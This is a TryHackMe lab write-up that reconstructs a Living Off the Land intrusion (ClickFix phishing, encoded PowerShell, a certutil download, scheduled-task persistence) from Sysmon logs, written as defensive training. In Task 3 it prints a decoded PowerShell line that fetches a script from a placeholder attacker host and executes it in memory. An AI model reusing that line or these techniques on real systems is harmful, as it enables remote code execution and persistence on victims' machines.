# Day 18: Homemade — Living Off the Land (LOTL) Attacks

|                    |                                                                           |
| ------------------ | ------------------------------------------------------------------------- |
| **Platform**       | TryHackMe                                                                 |
| **Event**          | Advent of Cyber 2026, Day 18                                              |
| **Room**           | `Homemade — Living Off the Land (LOTL) Attacks`                                                             |
| **Type**           | Walkthrough — Windows lab machine, Sysmon/Event Viewer analysis           |
| **Estimated time** | 40 minutes                                                                |
| **Date completed** | 2026-12-19                                                                |
| **Tags**           | `lotl` `lolbins` `sysmon` `powershell` `certutil` `persistence` `aoc2026` |

> **Disclaimer:** This writeup documents concepts, investigation methodology, and defensive observations only, in line with TryHackMe's rules. Sensitive values and challenge answers are intentionally omitted.

---

## Overview

An EDR alert reports unusual outbound traffic from `WAREVILLE-DSKTP-007`, the workstation assigned to Marge Reeves, a Power Grid control-room technician.

Interestingly, no antivirus alert preceded the activity.

The investigation uses Sysmon logs to reconstruct a Living Off the Land (LOTL) attack. Instead of deploying custom malware, the attackers abused trusted Windows utilities to execute commands, download a second-stage payload, and establish persistence.

This room demonstrates why monitoring trusted tools and their behaviour is just as important as detecting known malicious files.

### Learning objectives

1. Understand Living Off the Land (LOTL) attacks and why attackers abuse trusted Windows tools known as LOLBins.
2. Learn how LOTL techniques can evade traditional antivirus detection and blend into legitimate administrative activity.
3. Analyse Sysmon logs to reconstruct an attack chain involving process execution, network connections, file creation, and persistence.

**Lab environment:** A Windows machine containing `.evtx` log artefacts and a reconstructed phishing website on the Desktop.

---

## Task 2: What is Living Off the Land?

McSkidy reviews a full week of antivirus alerts from the Power Grid fleet but finds zero detections related to the intrusion.

The reason is that the attackers did not rely on custom malware. They used tools already installed on the compromised Windows workstation.

### Understanding LOTL

**Living Off the Land (LOTL)** is an attack technique in which adversaries abuse legitimate, pre-installed operating system tools and processes to execute malicious actions, move through a network, download payloads, or maintain access.

These trusted tools are commonly referred to as **LOLBins — Living Off the Land Binaries**.

### Why LOTL attacks are effective

| Reason | Explanation |
|---|---|
| Digitally signed | Tools may be signed by Microsoft or another trusted vendor. |
| Signature-based antivirus limitations | Traditional antivirus often focuses on identifying known malicious files rather than legitimate tools being misused. |
| Blends into administrative activity | PowerShell, CMD, Scheduled Tasks, `certutil`, and `rundll32` are commonly used by system administrators. |
| Reduced forensic footprint | Fileless or memory-based execution may leave no newly created executable at the initial execution stage. |

**Important detection principle:**

Instead of asking only:

> Is this file malicious?

Defenders should also ask:

> Is a legitimate tool being used in an unusual or suspicious way?

**Reference resources:**
- [LOLBAS Project](https://lolbas-project.github.io/) — documents Windows binaries and their potential abuse.
- [GTFOBins](https://gtfobins.github.io/) — a similar resource for Unix/Linux binaries.

---

## Task 3: From Phishing to LOTL Execution

### How Marge was tricked: ClickFix

Marge received an email about the town-wide **Winter Paid Leave Program**. The message linked to a fake Wareville Paid Leave Claim Portal.

The website displayed a CAPTCHA-style verification page asking the visitor to confirm that they were human.

However, the page was not performing a normal verification process.

**Observation:** JavaScript on the page copied a PowerShell command to the clipboard and displayed instructions asking the victim to:

1. Press `Windows + R` to open the Run dialog.
2. Press `Ctrl + V` to paste the supposed verification command.
3. Press `Enter` to execute it.

### Understanding ClickFix

**ClickFix** is a social-engineering technique that tricks users into executing attacker-supplied commands themselves.

Instead of relying on a conventional malicious attachment or software exploit, attackers manipulate the victim into running a command through a familiar operating-system interface.

In this investigation, Marge was using an Administrator account for daily work. Consequently, the command executed with elevated privileges.

### Investigating process execution — Sysmon Event ID 1

I opened `task3-logs.evtx` in Windows Event Viewer.

The file contained Sysmon Event ID 1 (Process Creation) and Event ID 3 (Network Connection).

**Key observations from the Process Create event:**

| Field | Value / observation |
|---|---|
| `Image` | `powershell.exe` |
| `ParentImage` | `explorer.exe` |
| `CommandLine` | PowerShell launched with `-nop`, `-w hidden`, and `-ec` arguments |
| `User` | `WAREVILLE-DSKTP-007\Administrator` |
| `IntegrityLevel` | High |

### Why these signals matter

| Signal | Security significance |
|---|---|
| `explorer.exe` spawning `powershell.exe` | Can be legitimate, but in this case it was consistent with the user executing a copied command through the Run dialog. |
| `-EncodedCommand` / `-enc` / `-ec` | Encodes the command, making its contents less readable during initial log review. |
| `-w hidden` | Runs PowerShell with a hidden window. |
| `-nop` | Prevents loading the user's PowerShell profile. |

A process name alone does not establish malicious activity. The parent process, command-line arguments, user context, and surrounding events provide the necessary context.

### Decoding the Base64 command

The PowerShell command contained an encoded argument.

I used **CyberChef** with the following recipe:

1. `From Base64`
2. `Decode text`
3. Character encoding: `UTF-16LE (1200)`

PowerShell's `-EncodedCommand` option uses UTF-16LE encoding.

The decoded command revealed an in-memory download-and-execute pattern:

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://<attacker-ip>/update.ps1')
```

**What it means:**

- `DownloadString` retrieves script content from a remote server.
- `IEX` is an alias for `Invoke-Expression`.
- The retrieved script is passed directly for execution.

This means the initial script can execute in memory without first being saved as a normal script file on disk.

### Confirming the network connection — Sysmon Event ID 3

I then examined the corresponding Sysmon Event ID 3 entry.

It confirmed an outbound connection associated with `powershell.exe` to the attacker's server on the port used for the download.

This network evidence supported the process-execution findings and helped establish that the download activity reached the external infrastructure.

**Key learning:** File-based antivirus detection may miss malicious activity when the initial script is executed directly in memory.

---

## Task 4: Downloading the Second-Stage Payload with LOLBins

The downloaded `update.ps1` script was responsible for retrieving the next-stage executable.

The investigation identified another trusted Windows utility: `certutil.exe`.

### Understanding certutil.exe

`certutil.exe` is a legitimate Windows certificate-management utility. However, it also supports functionality that can be abused to retrieve remote files.

This makes it an important binary for defenders to monitor.

### Other LOLBins with download capabilities

| Tool | Normal purpose | Potential abuse |
|---|---|---|
| `bitsadmin.exe` | Manages background file transfers | Can be abused to retrieve remote files. |
| `curl.exe` | Transfers data from URLs | Can download files from external websites. |
| `mshta.exe` | Runs HTML applications | Can be abused to retrieve and execute remote content. |
| `certutil.exe` | Manages certificates | Can be misused for remote file retrieval. |

### Investigating the download — `task4-logs.evtx`

The log file contained:

- Sysmon Event ID 1 — Process Creation
- Sysmon Event ID 3 — Network Connection
- Sysmon Event ID 11 — File Created

**Key observations from Event ID 1:**

| Field | Value / observation |
|---|---|
| `Image` | `C:\Windows\System32\certutil.exe` |
| `ParentImage` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` |
| `ParentCommandLine` | Related to the encoded PowerShell command from Task 3 |
| `CommandLine` | Included `-urlcache`, `-split`, and `-f` arguments with a remote URL and destination path. |

### Understanding the suspicious arguments

| Argument | Normal context | Relevance to the investigation |
|---|---|---|
| `-urlcache` | Manages the local URL cache | Used as part of the remote file retrieval activity. |
| `-split` | Handles cached file data | Appeared in the observed download command. |
| `-f` | Forces an operation | Used in the observed file retrieval command. |

### Confirming file creation — Event ID 11

Sysmon Event ID 11 recorded a new file being created under:

`C:\Windows\`

The filename matched the second-stage executable referenced in the observed command.

This provided evidence that the download resulted in a file being written to disk.

**Important investigation lesson:** The presence of `certutil.exe` alone is not enough to classify an event as malicious.

The stronger indicators were the combination of:

- PowerShell as the parent process.
- Suspicious command-line arguments.
- A remote destination.
- A file created in the Windows directory.

---

## Task 5: Maintaining Access with LOLBins

After staging the second-stage executable, the attackers needed a way to maintain access even after a reboot or process termination.

This stage involved **persistence through Windows Scheduled Tasks**.

### Understanding scheduled-task persistence

Windows Scheduled Tasks allow jobs to run automatically at specified times or events, such as system startup or user logon.

They are commonly used for legitimate administrative activities, including backups and maintenance.

Attackers can abuse the same functionality to configure a payload to run automatically, allowing access to survive reboots.

### Investigating the malicious scheduled task

I opened `task5-logs.evtx` and investigated Sysmon Event ID 1 entries.

The log contained thousands of routine system events, making manual review impractical.

After filtering the relevant process-creation events, I identified activity associated with scheduled-task registration.

**Observation:**

- A native Windows task-scheduling utility was used to register a new task.
- The task name was designed to resemble a legitimate Windows update component.
- The task was configured to execute whenever a user logged on.

### Why the task name matters

Attackers may use names that resemble legitimate system components to make malicious tasks less noticeable during casual administrative reviews.

**Key learning:** Scheduled-task names should not be trusted without checking the executable path, task configuration, trigger, and associated process activity.

---

## Full Attack Chain

The investigation reconstructed the following sequence:

```text
Phishing email: Winter Paid Leave Program
                  |
                  v
Fake CAPTCHA page using ClickFix
                  |
                  v
PowerShell command copied to clipboard
                  |
                  v
Victim executes the command through Win + R
                  |
                  v
explorer.exe launches powershell.exe
                  |
                  v
Encoded PowerShell command is executed
                  |
                  v
Remote update.ps1 script is retrieved and
executed in memory
                  |
                  v
PowerShell launches certutil.exe
                  |
                  v
Second-stage executable is downloaded
                  |
                  v
Sysmon Event ID 11 records file creation
                  |
                  v
Scheduled task is registered
                  |
                  v
Task is configured to run at user logon
                  |
                  v
Persistence established
```

---

## Mistakes and Lessons Learned

| Initial approach / observation | What I learned |
|---|---|
| Initially focused on process names such as `certutil.exe` and `powershell.exe`. | Legitimate tool names alone do not prove malicious activity. |
| The Task 5 log contained thousands of entries. | Filtering by Event ID and suspicious process activity is essential when analysing large log files. |
| Considered the process name separately from its command line. | Parent-child relationships, arguments, user context, and network destinations provide stronger evidence together. |

---

## Tools and Techniques Used

| Tool / technique | Purpose |
|---|---|
| Windows Event Viewer | Opened and analysed `.evtx` Sysmon log files. |
| Sysmon Event ID 1 | Investigated process creation, parent-child relationships, and command-line arguments. |
| Sysmon Event ID 3 | Investigated process-associated network connections. |
| Sysmon Event ID 11 | Identified file creation activity. |
| CyberChef | Decoded the Base64-encoded PowerShell command using UTF-16LE. |
| `certutil.exe` | Investigated abuse of a legitimate Windows utility for remote file retrieval. |
| Scheduled Tasks | Investigated persistence through automatic execution at user logon. |
| LOLBAS | Reference for known Windows binary abuse patterns. |

---

## Defender's View

The investigation highlights several defensive measures:

1. **Monitor legitimate tools for abnormal behaviour.** Detection should focus on how trusted binaries are used, not only whether their files are known to be malicious.
2. **Monitor suspicious process relationships.** Investigate unusual parent-child combinations, particularly PowerShell launched with encoded or hidden-window arguments.
3. **Inspect encoded PowerShell commands.** Detect and decode suspicious `-EncodedCommand`, `-enc`, and `-ec` usage for analysis.
4. **Monitor LOLBins.** Investigate unexpected remote connections and file downloads involving `certutil.exe`, `bitsadmin.exe`, `curl.exe`, and `mshta.exe`.
5. **Audit Scheduled Tasks.** Review task names, executable paths, triggers, and associated command-line arguments.
6. **Apply least privilege.** Standard users should not perform routine daily work with Administrator privileges.
7. **Educate users about ClickFix.** Legitimate CAPTCHA or verification processes should never require users to paste commands into the Windows Run dialog.
8. **Use LOLBAS and GTFOBins as references.** These resources help defenders understand how trusted system binaries can be abused.

---

## Key Takeaways

- **LOTL** means abusing legitimate, pre-installed operating-system tools instead of deploying custom malware.
- **LOLBins** can be abused because they are trusted tools commonly found on Windows systems.
- **ClickFix** uses fake verification instructions to manipulate users into executing attacker-controlled commands.
- PowerShell can execute downloaded script content in memory, reducing the initial file-based footprint.
- Sysmon Event IDs **1, 3, and 11** help reconstruct process execution, network connections, and file creation.
- The parent process, full command line, user context, and network destination must be analysed together.
- Scheduled Tasks can be abused to establish persistence across user logons and system restarts.
- Traditional antivirus alone is not sufficient against attacks that abuse legitimate system functionality.

---

## Final Reflection

Day 18 helped me understand why Living Off the Land attacks can be difficult to detect.

The most important lesson was that a trusted Windows utility can still be part of a malicious attack chain. Analysing process relationships, command-line arguments, network activity, and Sysmon events together provides much better visibility than looking at individual process names.

This was a valuable hands-on introduction to Windows endpoint investigation and detection engineering.

---

**Written by: Maha Fatima**

Cybersecurity Enthusiast | Aspiring Application Security Analyst

- GitHub: https://github.com/maha27798
- LinkedIn: https://www.linkedin.com/in/maha-fatima-cyberdesign/

*Learning by doing. One challenge at a time. 🔐*
